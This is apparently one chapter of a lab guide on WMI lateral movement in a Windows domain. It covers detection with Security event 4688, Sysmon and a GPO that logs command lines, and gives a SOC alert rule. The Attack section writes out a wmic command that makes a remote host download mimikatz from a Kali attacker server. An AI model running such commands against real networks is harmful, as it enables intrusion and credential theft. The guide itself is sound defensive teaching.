# 03 · WMI lateral movement & logging

[⬅ 02 · LSASS](02-lsass-dump.md) · [README](../README.md) · Next: [04 · RDP & BloodHound ➡](04-rdp-hijack-bloodhound.md)

**MITRE ATT&CK:** [T1047 · Windows Management Instrumentation](https://attack.mitre.org/techniques/T1047/)

## 🎯 The idea

**WMI** is Windows' official remote-administration interface: from one machine you can query or control another, including **starting a program on it**. An attacker who already holds an admin account uses it to jump from machine to machine (*lateral movement* or *pivoting*), without installing anything. This is called **Living off the Land**.

By default this leaves **no trace** in the Security log. This chapter is about **detection, not prevention**: we don't forbid WMI (that would break administration), we turn the lights on.

```mermaid
flowchart LR
    DC["WIN-DC<br/>wmic /node:WIN-APP<br/>process call create"] -- "WMI (DCOM/RPC)" --> W["WIN-APP<br/>WmiPrvSE.exe"]
    W --> P["powershell.exe<br/>Invoke-WebRequest"]
    P -- "HTTP GET" --> K["KALI :8000<br/>mimikatz.exe"]
```

## 📚 Key concepts

| Term | Meaning |
|---|---|
| **WMI** (*Windows Management Instrumentation*) | Built-in management framework; `wmic` is its command-line client |
| **WmiPrvSE.exe** | *WMI Provider Host*: the process that executes WMI requests on the target |
| **Lateral movement / pivot** | Moving from one compromised machine to another |
| **Event 4688** | Security log: "A new process has been created" (requires auditing) |
| **Sysmon** (*System Monitor*) | Free Microsoft Sysinternals service that logs detailed system activity (event 1 = process creation, with hashes and parent process) |
| **Process tree** | Parent → child chain of processes; the core of endpoint investigation |

## ① Attack

### 1. Allow WMI through WIN-APP's firewall
*Control Panel → System and Security → Windows Firewall → Allow an app* → ☑ **Windows Management Instrumentation (WMI)** on the **Domain** profile.

![WMI allowed in the firewall](../images/03-wmi/01-firewall-wmi.png)

### 2. From WIN-DC, run a process on WIN-APP
In `cmd` on WIN-DC, logged on as a Domain Admin:
```
wmic /node:192.168.11.19 process call create "powershell.exe -c Invoke-WebRequest -Uri http://192.168.11.64:8000/mimikatz.exe -OutFile C:\Tools\mimi2.exe -UseBasicParsing"
```
- `/node:192.168.11.19` is the remote machine to act on.
- `process call create "…"` means "create a process with this command line" on the remote machine.
- No `/user` or `/password` is needed: it reuses the current session's credentials.

`ReturnValue = 0` means success:

![wmic returns a ProcessId and ReturnValue = 0](../images/03-wmi/02-wmic-process-create.png)

The download request comes from **.19**, which means WIN-APP obeyed an order sent from WIN-DC:

![Kali's web server log: GET from 192.168.11.19](../images/03-wmi/03-kali-http-requests.png)

### 3. Prove the blind spot
On WIN-APP:
```powershell
dir C:\Tools
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} | Where-Object Message -like '*mimi2*'
```
- `-FilterHashtable @{LogName='Security'; Id=4688}` reads process-creation events from the Security log.
- `Where-Object Message -like '*mimi2*'` keeps only the events mentioning mimi2 (`*` = anything before or after).

![mimi2.exe dropped; the most recent 4688 events predate the attack](../images/03-wmi/04-file-dropped.png)

**✅ PROOF (of the problem):** the search returns **nothing**. The attack left no trace.

![Empty result: no event mentions mimi2](../images/03-wmi/05-PROOF-no-trace.png)

## ② Hardening = visibility

### a) Sysmon on WIN-APP
```powershell
Invoke-WebRequest -Uri http://192.168.11.64:8000/sysmon/sysmon64.exe -OutFile C:\Tools\Sysmon64.exe -UseBasicParsing
C:\Tools\Sysmon64.exe -accepteula -i
```
- `-accepteula` accepts the licence without a prompt.
- `-i` installs Sysmon as a permanent service and driver.

> ⚠️ Linux web servers are **case-sensitive**: the file in the Sysinternals zip is `sysmon64.exe` (lower case). `Sysmon64.exe` returns **404**.

![Sysmon v15.3 installed and started](../images/03-wmi/06-sysmon-installed.png)

### b) GPO `Hardening-Journalisation` (on WIN-DC)

| Path (English) | Setting | Value |
|---|---|---|
| *Computer Configuration → Policies → Windows Settings → Security Settings → Advanced Audit Policy Configuration → Audit Policies → Detailed Tracking* | **Audit Process Creation** (*Auditer la création du processus*) | ☑ Success |
| *Computer Configuration → Policies → Administrative Templates → System → Audit Process Creation* | **Include command line in process creation events** (*Inclure la ligne de commande…*) | Enabled |

Without the second setting you would know *that* PowerShell started, but not *what* it ran.

![Audit Process Creation: Success](../images/03-wmi/07-gpo-audit-process-creation.png)
![Include command line: Enabled](../images/03-wmi/08-gpo-command-line.png)

Then `gpupdate /force` on WIN-APP.

## ③ Verification

Replay from WIN-DC with a new file name (`mimi3.exe`), then on WIN-APP:

**Windows Security log:**
```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} -MaxEvents 30 | Where-Object Message -like '*mimi3*' | Format-List TimeCreated, Message
```
**✅ PROOF:** *Creator Process Name* = `C:\Windows\System32\wbem\WmiPrvSE.exe`, and the full command line, including the attacker's IP.

![Event 4688: parent WmiPrvSE.exe, command line with the Kali URL](../images/03-wmi/09-PROOF-event-4688.png)

**Sysmon:**
```powershell
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' | Where-Object { $_.Id -eq 1 -and $_.Message -like '*mimi3*' } | Select-Object -First 1 | Format-List Message
```
- `-LogName '…Sysmon/Operational'` is Sysmon's own log.
- `$_.Id -eq 1` keeps event 1 (*Process Create*). `$_` is "the current event"; `-eq` means "equals".

**✅ PROOF:** full chain `WmiPrvSE → powershell → conhost`, with SHA-256 hash, user and parent command line.

![Sysmon event 1 with ParentCommandLine and hashes](../images/03-wmi/10-PROOF-sysmon-event1.png)

## 🔍 Detection rule (SOC)

> **Alert** when `ParentImage` ends with `WmiPrvSE.exe` **and** `Image` is `powershell.exe` / `cmd.exe` **and** the command line contains `Invoke-WebRequest`, `DownloadString`, `-enc` or an IP address.

Legitimate administrators rarely make WMI spawn a shell that downloads files. This is a high-signal, low-noise rule, easy to write in a SIEM (Elastic, Splunk, Sentinel).

## 💡 Lessons

- The PowerShell log (*Windows PowerShell*, event 600) already contained the command: **the trace existed, but nobody was looking.** Logging without central collection and alerting is useless.
- To actually **reduce** the risk: restrict WMI in the firewall to admin jump hosts, reduce the number of local administrators, deploy **LAPS**, apply **tiering**.

[⬅ 02 · LSASS](02-lsass-dump.md) · [README](../README.md) · Next: [04 · RDP & BloodHound ➡](04-rdp-hijack-bloodhound.md)
